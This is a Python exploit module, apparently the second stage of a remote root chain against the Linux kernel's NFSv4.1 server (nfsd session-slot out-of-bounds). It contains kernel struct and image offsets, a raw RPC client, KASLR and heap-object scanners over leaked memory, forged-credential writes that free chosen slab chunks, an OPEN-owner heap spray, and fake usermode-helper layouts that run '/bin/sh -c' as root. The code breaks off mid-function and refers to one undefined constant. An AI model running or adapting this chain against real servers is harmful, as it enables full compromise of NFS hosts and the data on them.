#!/usr/bin/env python3
"""free_chain.py -- post-leak half of the CVE-2026-99362 chain (nfsd4 session
slot OOB, NFSv4.1 over TCP).

Everything up to and including the heap leak is assumed done.  This module
takes what a leak stage already produced and turns it into a root command:

    blob     3840-byte page blob read through the forged slot (OOB read)
    base     absolute kernel address of blob[0] (live nfsd4_conn slab page)
    slide    KASLR slide (__START_KERNEL_map relative)
    victim   16-byte session id whose slots we may forge and free

Chain implemented here (all offsets verified against the 5.10 tree in
/tmp/nfs4state.c and the upstream v5.10 headers, see OFFSETS below):

  1. three adjacent live `nfsd4_conn` chunks A = base+o, S = A+0x40,
     T = A+0x80 are located in the blob (scan_conns/find_triple);
  2. three forged `svc_cred`s are planted in the victim's slot array, one
     per slot, so that DESTROY_SESSION -> free_session_slots() -> kfree()
     frees A, S and T into kmalloc-64 (free path rule: cr_group_info MUST
     be 0, see forge_cred_tag());
  3. the same COMPOUND that destroys the session then OPENs with unique
     64-byte open-owner names; alloc_stateowner() -> xdr_netobj_dup() ->
     kmemdup(len) gives one kmalloc-64 chunk per OPEN filled with our 64
     bytes (nfs4state.c:4507), so the freshly freed A/S/T are reclaimed
     with layout_A/layout_S/layout_T in freelist (LIFO) order;
  4. the transport whose xpt_users holds A is closed: call_xpt_users()
     (svc_xprt.c:1012) does list_del_init() then u->callback(u), which is
     call_usermodehelper_exec_work() with work = &A->cn_xpt_user, i.e.
     sub_info = A + 0x18, path = A + 0x40 (chunk S), argv = A + 0x48;
  5. /bin/sh -c '<cmd>' runs as root and the proof is read back over NFS.

Usage
-----
  python3 free_chain.py --selftest
  python3 free_chain.py --blob leak.bin --base 0xffff88810a2b3000 \
          --slide 0x3b000000 --victim <32 hex chars> --host 10.0.3.50 \
          [--port 2049] [--dry-run] [--trigger-fd 3,4]

`--dry-run` only validates blob/base/slide and prints the plan (no network).
`--selftest` is a pure, offline unit test of the struct offsets and the
layout builders; it never opens a socket.

Requires Python 3 only.  Authorised testing only.
"""

import argparse
import os
import socket
import struct
import sys
import time

# ---------------------------------------------------------------------------
# Struct offsets (x86_64, v5.10, CONFIG_SLAB_FREELIST_* on, no RANDSTRUCT)
#
# struct nfsd4_conn (fs/nfsd/nfs4state.c, alloc_conn()/nfsd4_register_conn()):
#   struct list_head cn_persession;     0x00
#   struct svc_xprt *cn_xprt;           0x10
#   struct svc_xpt_user cn_xpt_user;    0x18  (= {list 0x18/0x20, cb 0x28})
#   struct nfsd4_session *cn_session;   0x30
#   u32 cn_flags;                       0x38
#   sizeof                              0x40
#
# struct subprocess_info (include/linux/umh.h @ v5.10):
#   struct work_struct work;            0x00  (0x20 bytes)
#   struct completion *complete;        0x20
#   const char *path;                   0x28
#   char **argv;                        0x30
#   char **envp;                        0x38
#   int wait;                           0x40
#   int retval;                         0x44
#   int (*init)(...);                   0x48
#   void (*cleanup)(...);               0x50
#   void *data;                         0x58
#   sizeof                              0x60
#
# call_usermodehelper_exec_work() takes `work`, so with
# sub_info = container_of(work, struct subprocess_info, work) and
# work = &conn->cn_xpt_user = conn + 0x18:
#   path    = conn + 0x18 + 0x28 = conn + 0x40   -> chunk S
#   argv    = conn + 0x48                        -> chunk S + 0x08
#   envp    = conn + 0x50                        -> chunk S + 0x10
#   wait    = conn + 0x58                        -> chunk S + 0x18
#   init    = conn + 0x60                        -> chunk S + 0x20
#   cleanup = conn + 0x68                        -> chunk S + 0x28
#   data    = conn + 0x70                        -> chunk S + 0x30
#   the command strings live in chunk T = conn + 0x80.
# ---------------------------------------------------------------------------
CN_PERSESSION    = 0x00
CN_PERSESSION_PREV = 0x08
CN_XPRT          = 0x10
CN_XPT_USER      = 0x18
CN_XPT_USER_NEXT = 0x18
CN_XPT_USER_PREV = 0x20
CN_XPT_USER_CB   = 0x28
CN_SESSION       = 0x30
CN_FLAGS         = 0x38
CN_SIZE          = 0x40
SVCPT_USER_SIZE  = 0x18       # sizeof(struct svc_xpt_user)

WORK_SIZE        = 0x20
WORK_FUNC        = 0x18

SI_WORK          = 0x00
SI_COMPLETE      = 0x20
SI_PATH          = 0x28
SI_ARGV          = 0x30
SI_ENVP          = 0x38
SI_WAIT          = 0x40
SI_RETVAL        = 0x44
SI_INIT          = 0x48
SI_CLEANUP       = 0x50
SI_DATA          = 0x58
SI_SIZE          = 0x60

CR_UID           = 0x00
CR_GID           = 0x04
CR_GROUP_INFO    = 0x08
CR_FLAVOR        = 0x10
CR_RAW_PRINCIPAL = 0x18
CR_PRINCIPAL     = 0x20
CR_TARG_PRINC    = 0x28
CR_GSS_MECH      = 0x30
SVC_CRED_SIZE    = 0x38

# struct nfsd4_slot (72 bytes, kmalloc-96 for maxresp_cached = 100):
#   u32 sl_seqid; __be32 sl_status; struct svc_cred sl_cred;   -> cred at +8
#   u32 sl_datalen (+0x40); u16 sl_opcnt (+0x44); u8 sl_flags (+0x46);
#   char sl_data[] (+0x47).
# The replay-cache copy lands one byte early, so tag byte i lands at
# neighbour + i + 7 (tag[1] -> neighbour+8, i.e. cred byte 0).
SL_CRED_OFF      = 0x08
SL_DATALEN_OFF   = 0x40
SL_OPCNT_OFF     = 0x44
SL_FLAGS_OFF     = 0x46
OOB_PAYLOAD_BIAS = 7
TAG_CRED         = SL_CRED_OFF - OOB_PAYLOAD_BIAS      # 1
TAG_DATALEN      = SL_DATALEN_OFF - OOB_PAYLOAD_BIAS   # 57
TAG_OPCNT        = SL_OPCNT_OFF - OOB_PAYLOAD_BIAS     # 61
TAG_FLAGS        = SL_FLAGS_OFF - OOB_PAYLOAD_BIAS     # 63
SLOT_SIZE        = 0x48
SLOT_PER_PAGE    = 42        # kmalloc-96: 42 objects / 4 KiB page

NFSD4_SLOT_INUSE       = 0x01
NFSD4_SLOT_CACHETHIS   = 0x02
NFSD4_SLOT_INITIALIZED = 0x04
NFSD4_SLOT_CACHED      = 0x08

# If a conn is the only user of its transport, register_xpt_user() linked it
# into xprt->xpt_users, so list.next == list.prev == &xprt->xpt_users.
# v5.10 header arithmetic gives 0x1d8, the PoC measured 0x1e0; the singleton
# test below only needs next == prev, so the exact offset is not load bearing.
XPT_USERS_OFF    = 0x1e0

# nfsd4_session: se_conns is a list_head at +0x98; a conn's cn_persession
# must be self-linked to it so a later nfsd4_del_conns() stays consistent.
SE_CONNS_OFF     = 0x98

# ---------------------------------------------------------------------------
# Kernel image offsets (5.10.0-46-cloud-amd64, Debian 5.10.262-1)
# ---------------------------------------------------------------------------
KTEXT            = 0xffffffff81000000
KBASE_RANGE      = 0x40000000
KSTEP            = 0x200000
HLO, HHI         = 0xffff800000000000, 0xffffc90000000000
MODLO, MODHI     = 0xffffffffc0000000, 0xfffffffff0000000
POISON1, POISON2 = 0xdead000000000100, 0xdead000000000122
CUMH_OFF         = 0x9cdc0          # call_usermodehelper_exec_work
SH_OFF           = 0x10753d1        # "/bin/sh"

ANCHORS = (0x1262c0, 0x17d0e40, 0x17d8cc0, 0x1802b20,
           0x350c0, 0x35180, 0x39740, 0xe3a000, 0xe445c0, 0xe44ee0,
           0xe45700, 0xe457c0, 0xe458e0, 0xe46580, 0xe46fc0, 0xe48fa0,
           0x16521e0, 0x16526e8)

# ---------------------------------------------------------------------------
# RPC / NFSv4.1 protocol helpers (copied from nfs2root_final.py, no import)
# ---------------------------------------------------------------------------
CACHED, NSLOTS, DATALEN = 100, 84, 3840
LEAK_WINDOW = DATALEN

OP_OPEN, OP_PUTROOTFH, OP_LOOKUP, OP_GETFH, OP_PUTFH = 18, 24, 15, 10, 22
OP_DESTROY, OP_READ, OP_SEQUENCE = 44, 25, 53
OP_EXCHANGE_ID, OP_CREATE_SESSION = 42, 43
AUTH_NULL, AUTH_UNIX = 0, 1

DEFAULT_EXPORT = (b"srv", b"nfs", b"shared")
DEFAULT_PROOF = b"r"


def p32(x):
    return struct.pack(">I", x & 0xFFFFFFFF)


def p64(x):
    return struct.pack(">Q", x & 0xFFFFFFFFFFFFFFFF)


def pad4(n):
    return (4 - n % 4) % 4


def opaque(b):
    return p32(len(b)) + b + b"\x00" * pad4(len(b))


def u32(b, o):
    return struct.unpack_from(">I", b, o)[0]


def q64(b, o):
    return struct.unpack_from("<Q", b, o)[0]


def d32(b, o):
    return struct.unpack_from("<I", b, o)[0]


def put64(b, o, v):
    struct.pack_into("<Q", b, o, v & 0xFFFFFFFFFFFFFFFF)


def put32(b, o, v):
    struct.pack_into("<I", b, o, v & 0xFFFFFFFF)


def rpc(xid, body, flavor=AUTH_NULL):
    if flavor == AUTH_NULL:
        cred = p32(AUTH_NULL) + p32(0)
    else:
        cb = p32(0) + opaque(b"x") + p32(0) + p32(0) + p32(0)
        cred = p32(AUTH_UNIX) + p32(len(cb)) + cb
    return (p32(xid) + p32(0) + p32(2) + p32(100003) + p32(4) + p32(1)
            + cred + p32(0) + p32(0) + body)


def compound(tag, ops):
    return opaque(tag) + p32(1) + p32(len(ops)) + b"".join(ops)


def chan(cached, slots):
    return (p32(0) + p32(1048576) + p32(1048576) + p32(cached)
            + p32(16) + p32(slots) + p32(0))


def create_session(clid, seq, cached, slots):
    return (p32(OP_CREATE_SESSION) + p64(clid) + p32(seq) + p32(0)
            + chan(cached, slots) + chan(0, 1) + p32(0) + p32(1) + p32(0))


def sequence(sid, seqid, cachethis, slot):
    return p32(OP_SEQUENCE) + sid + p32(seqid) + p32(slot) + p32(0) + p32(cachethis)


def open_with_owner(clid, owner):
    """OPEN(claim = CLAIM_FH, createmode = NOCREATE) with a controlled owner.

    The owner name is the spray primitive: nfsd4_process_open1() ->
    alloc_init_open_stateowner() -> alloc_stateowner() -> xdr_netobj_dup() ->
    kmemdup(owner, len) allocates exactly len bytes and fills them with our
    bytes at offset 0 (nfs4state.c:4507).  Owners must be unique per OPEN or
    find_openstateowner_str() reuses the existing stateowner (no allocation).
    """
    return (p32(OP_OPEN) + p32(0) + p32(1) + p32(0) + p64(clid)
            + opaque(owner) + p32(0) + p32(4))


class NFS:
    """Minimal blocking NFSv4.1-over-TCP RPC client (one COMPOUND per call)."""

    def __init__(self, host, port=2049, timeout=25):
        self.s = socket.create_connection((host, port), timeout=10)
        self.s.settimeout(timeout)
        self.xid = 0x70000000 + (os.getpid() & 0xFFF)

    def call(self, body, flavor=AUTH_NULL):
        self.xid += 1
        msg = rpc(self.xid, body, flavor)
        self.s.sendall(p32(0x80000000 | len(msg)) + msg)
        return self.recv()

    def recv(self):
        data, last = b"", False
        while not last:
            h = self.s.recv(4)
            if len(h) < 4:
                return None
            n = struct.unpack(">I", h)[0]
            last = bool(n & 0x80000000)
            n &= 0x7FFFFFFF
            chunk = b""
            while len(chunk) < n:
                part = self.s.recv(n - len(chunk))
                if not part:
                    return None
                chunk += part
            data += chunk
        if len(data) < 24 or data[4:8] != p32(1) or data[8:12] != p32(0):
            return None
        off = 20 + ((struct.unpack(">I", data[16:20])[0] + 3) // 4) * 4
        if off + 4 > len(data) or u32(data, off) != 0:
            return None
        return data[off + 4:]

    def close(self):
        try:
            self.s.close()
        except OSError:
            pass


def walk(r):
    """COMPOUND4res -> (status, [(opnum, op_status, result_offset), ...])."""
    if not r or len(r) < 12:
        return None, []
    st = u32(r, 0)
    off = 4
    tl = u32(r, off)
    off += 4 + tl + pad4(tl)
    n = u32(r, off)
    off += 4
    ops = []
    for _ in range(n):
        if off + 8 > len(r):
            break
        opn, ost = u32(r, off), u32(r, off + 4)
        off += 8
        ops.append((opn, ost, off))
        if ost:
            break
        if opn == OP_SEQUENCE:
            off += 36
        elif opn in (OP_PUTROOTFH, OP_PUTFH, OP_DESTROY, OP_CLOSE, OP_LOOKUP):
            pass
        elif opn == OP_GETFH:
            ln = u32(r, off)
            off += 4 + ln + pad4(ln)
        elif opn == OP_READ:
            ln = u32(r, off + 4)
            off += 8 + ln + pad4(ln)
        elif opn == OP_CREATE_SESSION:
            off += 16 + 8 + 56
        else:
            break
    return st, ops


# ---------------------------------------------------------------------------
# Blob analysis
# ---------------------------------------------------------------------------
def scan_conns(blob):
    """Find conn-shaped records in a leaked page.

    Heuristics (same as the reference leak stage): module-text callback at
    +0x28, heap pointers at +0x10/+0x30, cn_flags < 4.
    """
    out = []
    for o in range(0, len(blob) - CN_SIZE + 1):
        cb = q64(blob, o + CN_XPT_USER_CB)
        if not (MODLO <= cb < MODHI):
            continue
        xp = q64(blob, o + CN_XPRT)
        se = q64(blob, o + CN_SESSION)
        if not (HLO <= xp < HHI and HLO <= se < HHI):
            continue
        if blob[o + CN_FLAGS] > 3:
            continue
        out.append(dict(o=o, xp=xp, ses=se,
                        nx=q64(blob, o + CN_XPT_USER_NEXT),
                        pr=q64(blob, o + CN_XPT_USER_PREV),
                        q0=q64(blob, o), q8=q64(blob, o + 8),
                        cb=cb))
    return out


def vote_conn_base(conns):
    """Absolute address of the first conn record (blob[0]'s page offset)."""
    import collections
    v = collections.Counter()
    for c in conns:
        if c['q0'] == POISON1 and c['q8'] == POISON2:      # freed: self-pointer
            own = c['nx'] - CN_XPT_USER
            if HLO <= own < HHI:
                v[own - c['o']] += 1
    for a in conns:                                        # live cross-links
        for link in (a['nx'], a['pr']):
            t = link - CN_XPT_USER
            if not (HLO <= t < HHI):
                continue
            for b in conns:
                v[t - b['o']] += 1
    if not v:
        return None
    base, n = v.most_common(1)[0]
    return base if n >= 2 else None


def vote_slide(blob):
    """KASLR slide from kernel-image pointers found anywhere in the blob."""
    import collections
    v = collections.Counter()
    for o in range(0, len(blob) - 8):
        q = q64(blob, o)
        if not (KTEXT <= q < KTEXT + KBASE_RANGE):
            continue
        for a in ANCHORS:
            s = q - KTEXT - a
            if 0 <= s < KBASE_RANGE and s % KSTEP == 0:
                v[s] += 1
    if not v:
        return None
    s, n = v.most_common(1)[0]
    return s if n >= 2 else None


def find_triple(conns, base=0, victim_session=None):
    """Pick A/S/T: three adjacent live conns at A, A+0x40, A+0x80.

    Preference order:
      * chunks inside one 4 KiB page (a single kmalloc-64 slab, so the three
        kfree()s land on the same freelist and stay LIFO-ordered);
      * A with a singleton xpt_users list (nx == pr), so call_xpt_users()
        terminates after exactly one callback;
      * conns that do not belong to `victim_session` (destroying the victim
        must not free A/S/T a second time through nfsd4_del_conns()).
    """
    by_off = {c['o']: c for c in conns}
    page_end = 0x1000 - 3 * CN_SIZE
    cands = []
    for o, c in by_off.items():
        s = by_off.get(o + CN_SIZE)
        t = by_off.get(o + 2 * CN_SIZE)
        if not (s and t):
            continue
        in_page = (o & 0xFFF) <= page_end
        singleton = (c['nx'] == c['pr'])
        owned = victim_session is not None and (
            c['ses'] == victim_session or s['ses'] == victim_session
            or t['ses'] == victim_session)
        rank = (0 if (in_page and singleton and not owned) else
                1 if (in_page and not owned) else
                2 if in_page else 3)
        cands.append((rank, base + o, c, s, t, singleton, owned))
    if not cands:
        return None
    cands.sort(key=lambda x: (x[0], x[1]))
    rank, a, c, s, t, singleton, owned = cands[0]
    warnings = []
    if not singleton:
        warnings.append("A's xpt_users list is not a singleton (nx != pr): "
                        "call_xpt_users() may not terminate cleanly")
    if owned:
        warnings.append("A/S/T belong to the victim session: destroying it "
                        "frees those conns too (double free)")
    return dict(A=a, S=a + CN_SIZE, T=a + 2 * CN_SIZE,
                cA=c, cS=s, cT=t, singleton=singleton, owned=owned,
                warnings=warnings)


# ---------------------------------------------------------------------------
# Chunk builders (pure; no I/O)
# ---------------------------------------------------------------------------
def layout_A(ses, xp, nx, pr, cumh, stamp=0):
    """64-byte replacement for conn chunk A (+ its work_struct/sub_info view).

    A+0x18 is the svc_xpt_user *and* the embedded work_struct:
      u.list.next / prev  -> the real neighbours, so list_del_init() and the
                             while (!list_empty()) loop of call_xpt_users()
                             both behave (singleton: nx == pr == xp+0x1e0)
      u.callback          -> call_usermodehelper_exec_work()
      cn_xprt             -> the real transport
      cn_persession       -> self-linked to se_conns (never walked here)
      cn_flags            -> 0, which is also sub_info->complete (NULL keeps
                             umh_complete() from calling complete() on junk)
    `stamp` is written at 0x34 (unused upper half of cn_session) so every
    OPEN in a spray has a unique owner name.
    """
    b = bytearray(CN_SIZE)
    put64(b, CN_PERSESSION, ses + SE_CONNS_OFF)
    put64(b, CN_PERSESSION_PREV, ses + SE_CONNS_OFF)
    put64(b, CN_XPRT, xp)
    put64(b, CN_XPT_USER_NEXT, nx)
    put64(b, CN_XPT_USER_PREV, pr)
    put64(b, CN_XPT_USER_CB, cumh)
    put64(b, CN_SESSION, 0)
    put32(b, CN_FLAGS, 0)
    put32(b, 0x34, stamp)
    return bytes(b)


def layout_S(s, t, sh, stamp=0):
    """64-byte replacement for chunk S = A+0x40 = sub_info + 0x28.

    [0x00] path    = "/bin/sh"
    [0x08] argv    = T          (argv[0] = T[0] = "/bin/sh",
                                 argv[1] = T[8], argv[2] = T[0x10],
                                 argv[3] = T[0x18] = NULL)
    [0x10] envp    = NULL
    [0x18] wait    = 0 (UMH_NO_WAIT: kernel_thread + CLONE_PARENT, no
                       complete(), no cleanup(), no kfree of the forged chunk)
    [0x20] init    = NULL
    [0x28] cleanup = NULL
    [0x30] data    = NULL
    [0x1c] retval  = stamp (output-only field, safe to vary for uniqueness)
    [0x38] slack   -> s + 0x38 (valid pointer just past sizeof(subprocess_info),
                       kept from the reference chain; harmless either way)
    """
    b = bytearray(CN_SIZE)
    cs = lambda off: off - SI_PATH              # chunk-relative helper
    put64(b, cs(SI_PATH), sh)
    put64(b, cs(SI_ARGV), t)
    put64(b, 0x38, s + 0x38)
    put32(b, cs(SI_RETVAL), stamp)
    return bytes(b)


def layout_T(t, sh, cmd, stamp=0):
    """64-byte replacement for chunk T = A+0x80 = the argv array and strings."""
    b = bytearray(CN_SIZE)
    put64(b, 0x00, sh)              # argv[0] -> "/bin/sh"
    put64(b, 0x08, t + 0x20)        # argv[1] -> "-c"
    put64(b, 0x10, t + 0x23)        # argv[2] -> cmd
    # b[0x18:0x20] stays 0        # argv[3] == NULL (array terminator)
    b[0x20:0x23] = b"-c\x00"
    if 0x23 + len(cmd) > 0x38:
        raise ValueError("command too long: %d bytes (max 21)" % len(cmd))
    b[0x23:0x23 + len(cmd)] = cmd
    # b[0x23+len(cmd)] is the string NUL; 0x3c..0x40 is free for the stamp.
    put32(b, 0x3C, stamp)
    return bytes(b)


def build_chunks(a, s, t, cmd, sh, cumh, ses, xp, nx, pr):
    """(layout_A, layout_S, layout_T) for the addresses found in the blob."""
    return (layout_A(ses, xp, nx, pr, cumh),
            layout_S(s, t, sh),
            layout_T(t, sh, cmd))


def forge_cred_tag(principal, datalen=0):
    """Compound tag that rewrites the *neighbouring* slot's svc_cred.

    Only cr_principal is set (the address we want kfree()d); everything else
    is zero.  FREE PATH RULE: cr_group_info MUST be 0, because
    free_svc_cred() -> put_group_info() does a lock decl on the pointer, and
    the usual fixed GROUP_INFO (0xfffffe0000000008) is the read-only IDT page
    in the cpu_entry_area (measured #PF error_code 0x0003 in
    nfsd4_store_cache_entry).  kfree(NULL) is a no-op, so a zero cred is a
    safe cred.  sl_datalen = 0 and sl_flags = CACHETHIS|INITIALIZED|CACHED
    (no INUSE bit) keep the slot replayable/inert.

    `datalen` is normally 0.  A non-zero value turns the forged slot into a
    locator: replaying it returns `datalen` bytes of slot data, which is how
    --learn-slots discovers which index the write actually landed on.
    """
    t = bytearray(64)
    put32(t, TAG_CRED + CR_UID, 0)
    put32(t, TAG_CRED + CR_GID, 0)
    put64(t, TAG_CRED + CR_GROUP_INFO, 0)          # FREE PATH RULE
    put32(t, TAG_CRED + CR_FLAVOR, 0)
    put64(t, TAG_CRED + CR_RAW_PRINCIPAL, 0)
    put64(t, TAG_CRED + CR_PRINCIPAL, principal)
    put64(t, TAG_CRED + CR_TARG_PRINC, 0)
    put64(t, TAG_CRED + CR_GSS_MECH, 0)
    put32(t, TAG_DATALEN, datalen)
    struct.pack_into("<H", t, TAG_OPCNT, 1)
    t[TAG_FLAGS] = NFSD4_SLOT_CACHETHIS | NFSD4_SLOT_INITIALIZED | NFSD4_SLOT_CACHED
    return bytes(t)


def plan_forge_writes(a, s, t, nslots=NSLOTS, datalens=None):
    """Three (j0, slot, addr, tag) writes that free T, S, A in that order.

    free_session_slots() walks the slot array with an ascending index, and
    SLUB reuses freed objects LIFO, so the *last* slot freed ends up at the
    head of the freelist and is reclaimed by the first OPEN.  Hence:
    T in the lowest index, S in the middle, A in the highest.

    A tag written by SEQUENCE(slot = j0) overflows into the slot that follows
    j0 in memory; with a linear slot layout that is index j0+1, so each write
    targets index slot = j0 + 1.  The writes must be sent with decreasing j0:
    the operation on slot j0 rewrites slot j0's own credential, so a later
    (lower) j0 never clobbers an already forged slot.
    """
    if nslots < 4:
        raise ValueError("need at least 4 slots")
    slots = ((nslots - 3, t, "T"), (nslots - 2, s, "S"), (nslots - 1, a, "A"))
    writes = []
    for k, (idx, addr, name) in enumerate(slots):
        dl = datalens[k] if datalens else 0
        writes.append(dict(name=name, slot=idx, j0=idx - 1, addr=addr,
                           datalen=dl, tag=forge_cred_tag(addr, dl)))
    writes.sort(key=lambda w: -w['j0'])
    return writes


def open_order(writes):
    """Layout order for the OPEN spray, given the kfree() order.

    `writes` are the forge records ({'addr', 'slot', 'name'}); the slots are
    freed by ascending index (free_session_slots) and kmemdup() pops the SLUB
    freelist LIFO, so the highest index comes back first.  Returns
    [(addr, chunk_name)] in allocation (= OPEN) order.
    """
    return [(w['addr'], w['name']) for w in
            sorted(writes, key=lambda w: -w['slot'])]


# ---------------------------------------------------------------------------
# Offline model of the trigger (used by --selftest, harmless at runtime)
# ---------------------------------------------------------------------------
def _cstring(mem, addr, limit=32):
    out = b""
    for i in range(limit):
        c = mem(addr + i, 1)
        if not c or c == b"\x00":
            break
        out += c
    return out


def simulate_umh(chunks, a, s, t, sh, sh_bytes=b"/bin/sh"):
    """Replay call_xpt_users() + call_usermodehelper_exec_work() in software.

    `chunks` is (chunk_A, chunk_S, chunk_T); addresses a/s/t must match the
    chunks' absolute placement.  Returns what the kernel would see, with the
    argv array dereferenced out of the fake memory image.
    """
    def mem(addr, n):
        for base, buf in ((a, chunks[0]), (s, chunks[1]), (t, chunks[2])):
            if base <= addr and addr + n <= base + len(buf):
                return buf[addr - base:addr - base + n]
        if sh <= addr and addr + n <= sh + len(sh_bytes):
            return sh_bytes[addr - sh:addr - sh + n]
        return b"\x00" * n

    u = a + CN_XPT_USER
    si = u - SI_WORK
    info = dict(
        callback=q64(mem(a + CN_XPT_USER_CB, 8), 0),
        next=q64(mem(a + CN_XPT_USER_NEXT, 8), 0),
        prev=q64(mem(a + CN_XPT_USER_PREV, 8), 0),
        complete=q64(mem(si + SI_COMPLETE, 8), 0),
        path=q64(mem(si + SI_PATH, 8), 0),
        argv=q64(mem(si + SI_ARGV, 8), 0),
        envp=q64(mem(si + SI_ENVP, 8), 0),
        wait=d32(mem(si + SI_WAIT, 4), 0),
        init=q64(mem(si + SI_INIT, 8), 0),
        cleanup=q64(mem(si + SI_CLEANUP, 8), 0),
        data=q64(mem(si + SI_DATA, 8), 0),
    )
    info['path_str'] = _cstring(mem, info['path']) if info['path'] else b""
    argv = []
    p = info['argv']
    while p and len(argv) < 8:
        q = q64(mem(p, 8), 0)
        if q == 0:
            break
        argv.append(_cstring(mem, q))
        p += 8
    info['argv_str'] = argv
    info['argv_terminated'] = (p != 0) and (q64(mem(p, 8), 0) == 0)
    return info


# ---------------------------------------------------------------------------
# The chain driver (network)
# ---------------------------------------------------------------------------
class FreeChain:
    """Post-leak driver: forge creds, spray, close the transport."""

    def __init__(self, host, port=2049, export=DEFAULT_EXPORT,
                 proof=DEFAULT_PROOF, log=print):
        self.host, self.port = host, port
        self.export, self.proof = tuple(export), proof
        self.log = log
        self.ctl = NFS(host, port)
        self.clid = None
        self.carrier = None
        self.fh = None
        self.dirfh = None
        self._seq = 0

    # -- helpers ---------------------------------------------------------
    def next_seq(self):
        self._seq += 1
        return self._seq

    def putfh(self, fh):
        return p32(OP_PUTFH) + opaque(fh)

    def lookup(self, name):
        return p32(OP_LOOKUP) + opaque(name)

    def destroy(self, sid):
        return p32(OP_DESTROY) + sid

    # -- bootstrap -------------------------------------------------------
    def bootstrap(self):
        """EXCHANGE_ID + CREATE_SESSION(carrier) + resolve the export."""
        r = self.ctl.call(compound(b"", [
            p32(OP_EXCHANGE_ID) + p64(int.from_bytes(os.urandom(8), "big"))
            + opaque(b"fc-" + os.urandom(6).hex().encode()) + p32(0) + p32(0)
            + p32(0)]))
        st, ops = walk(r)
        if not ops or ops[0][1]:
            raise RuntimeError("EXCHANGE_ID failed (status %s)" % st)
        self.clid = struct.unpack_from(">Q", r, ops[0][2])[0]
        r = self.ctl.call(compound(b"", [create_session(self.clid, 1, CACHED, 4)]))
        st, ops = walk(r)
        if not ops or ops[0][1]:
            raise RuntimeError("CREATE_SESSION failed (status %s)" % st)
        self.carrier = r[ops[0][2]:ops[0][2] + 16]
        self.ctl.call(compound(b"", [sequence(self.carrier, self.next_seq(), 0, 0),
                                     p32(58) + p32(0)]))
        r = self.ctl.call(compound(
            b"G", [sequence(self.carrier, self.next_seq(), 0, 0), p32(OP_PUTROOTFH)]
            + [self.lookup(x) for x in self.export] + [p32(OP_GETFH)]), AUTH_UNIX)
        st, ops = walk(r)
        self.dirfh = next((r[o + 4:o + 4 + u32(r, o)] for n, s, o in ops
                           if n == OP_GETFH and not s), None)
        if not self.dirfh:
            raise RuntimeError("export %s not found"
                               % b"/".join(self.export).decode())
        for name in (b"LISEZMOI.txt", self.proof):
            r = self.ctl.call(compound(
                b"F", [sequence(self.carrier, self.next_seq(), 0, 0),
                       self.putfh(self.dirfh), self.lookup(name),
                       p32(OP_GETFH)]), AUTH_UNIX)
            st, ops = walk(r)
            self.fh = next((r[o + 4:o + 4 + u32(r, o)] for n, s, o in ops
                            if n == OP_GETFH and not s), None)
            if self.fh:
                break
        if not self.fh:
            raise RuntimeError("no usable file handle in the export")
        return self

    def wait_grace(self, tries=40, delay=5.0):
        """NFSv4 grace period: OPEN answers NFS4ERR_GRACE (10013) until over."""
        for _ in range(tries):
            r = self.ctl.call(compound(
                b"g", [sequence(self.carrier, self.next_seq(), 0, 0),
                       self.putfh(self.fh),
                       open_with_owner(self.clid, os.urandom(16))]), AUTH_UNIX)
            st, _ = walk(r)
            if st != 10013:
                return True
            time.sleep(delay)
        return False

    # -- slot-side helpers ----------------------------------------------
    def probe_seqid(self, sid, slot, limit=16):
        """Return the seqid that will be accepted next on (sid, slot).

        check_slot_seqid() accepts only sl_seqid+1, so a cachethis=0
        SEQUENCE that succeeds advances the slot and tells us the next
        value.  Failures (nfserr_seq_misordered) change nothing.
        """
        for s in range(1, limit + 1):
            r = self.ctl.call(compound(b"", [sequence(sid, s, 0, slot)]))
            if walk(r)[0] == 0:
                return s + 1
        return None

    def forge(self, sid, writes):
        """Plant cr_principal = addr in `writes` slots (decreasing j0)."""
        done = []
        for w in writes:
            seqid = self.probe_seqid(sid, w['j0'])
            if seqid is None:
                raise RuntimeError("no usable seqid for slot %d" % w['j0'])
            r = self.ctl.call(compound(w['tag'],
                                       [sequence(sid, seqid, 1, w['j0'])]))
            st = walk(r)[0]
            if st != 0:
                raise RuntimeError("forge write slot %d failed (status %s)"
                                   % (w['j0'], st))
            done.append(dict(w, seqid=seqid))
            self.log("[*] forged slot %d (j0=%d, seqid=%d) principal=%#x"
                     % (w['slot'], w['j0'], seqid, w['addr']))
        return done

    def identify(self, sid, datalens, seqid=1, nslots=NSLOTS):
        """Learn which slot index each forge write landed on (best effort).

        Only valid when the writes used distinct non-zero datalens (see
        --learn-slots): replaying a forged slot returns that many bytes,
        every other slot replays its own small reply, and an empty request
        tag keeps replay_matches_cache() happy.  `seqid` must be the seqid
        the slots currently hold (the leak stage primes every slot with 1).
        Returns {datalen: index} for the datalens it could resolve.
        """
        big = {}
        for i in range(nslots):
            r = self.ctl.call(compound(b"", [sequence(sid, seqid, 1, i)]))
            if r and len(r) > 512:
                big[len(r)] = i
        out, used = {}, set()
        for d in datalens:
            cand = [(abs(n - d), n) for n in big if n not in used]
            if not cand:
                continue
            delta, n = min(cand)
            if delta <= 64:
                out[d] = big[n]
                used.add(n)
        return out

    # -- the destructive step -------------------------------------------
    def spray_and_destroy(self, victim, order, rounds=4, per_round=13,
                          destroy_first=True):
        """one COMPOUND: SEQUENCE, PUTFH, [DESTROY], OPEN x per_round.

        `order` is [(addr, name)] in kmalloc-64 allocation order: the first
        entry is reclaimed by the first OPEN.  The first OPEN of the first
        round therefore takes the chunk that was freed last.
        """
        heads = [(n, self._chunks[n]) for _a, n in order[:3]]
        stamp = 0
        for k in range(rounds):
            ops = [sequence(self.carrier, self.next_seq(), 0, 0),
                   self.putfh(self.fh)]
            if k == 0 and destroy_first:
                ops.append(self.destroy(victim))
            for i in range(per_round):
                stamp += 1
                if i < len(heads):
                    name, chunk = heads[i]
                else:
                    name, chunk = "T", self._chunks['T']
                ops.append(open_with_owner(self.clid, self._stamp(chunk, stamp, name)))
            st, _ = walk(self.ctl.call(compound(b"S", ops), AUTH_UNIX))
            self.log("[*] spray round %d: %d OPENs (status %s)" % (k, per_round, st))
        return stamp

    STAMP_OFF = dict(A=0x34, S=0x1C, T=0x3C)   # dead field in each chunk

    @classmethod
    def _stamp(cls, chunk, n, name="T"):
        """Unique owner name: 64 bytes with a counter in the layout's slack.

        Every OPEN needs a unique open-owner string or nfsd reuses the
        existing stateowner and allocates nothing.  The counter goes in a
        field the umh path never reads: cn_session (A), retval (S) or the
        last four bytes of T (0x3C) -- never 0x38, which holds the command's
        NUL terminator.
        """
        b = bytearray(chunk)
        put32(b, cls.STAMP_OFF[name], n & 0xFFFFFFFF)
        return bytes(b)

    def arm(self, a, s, t, cA, cmd, slide):
        """Build the three chunks for the triple found in the blob."""
        sh = KTEXT + SH_OFF + slide
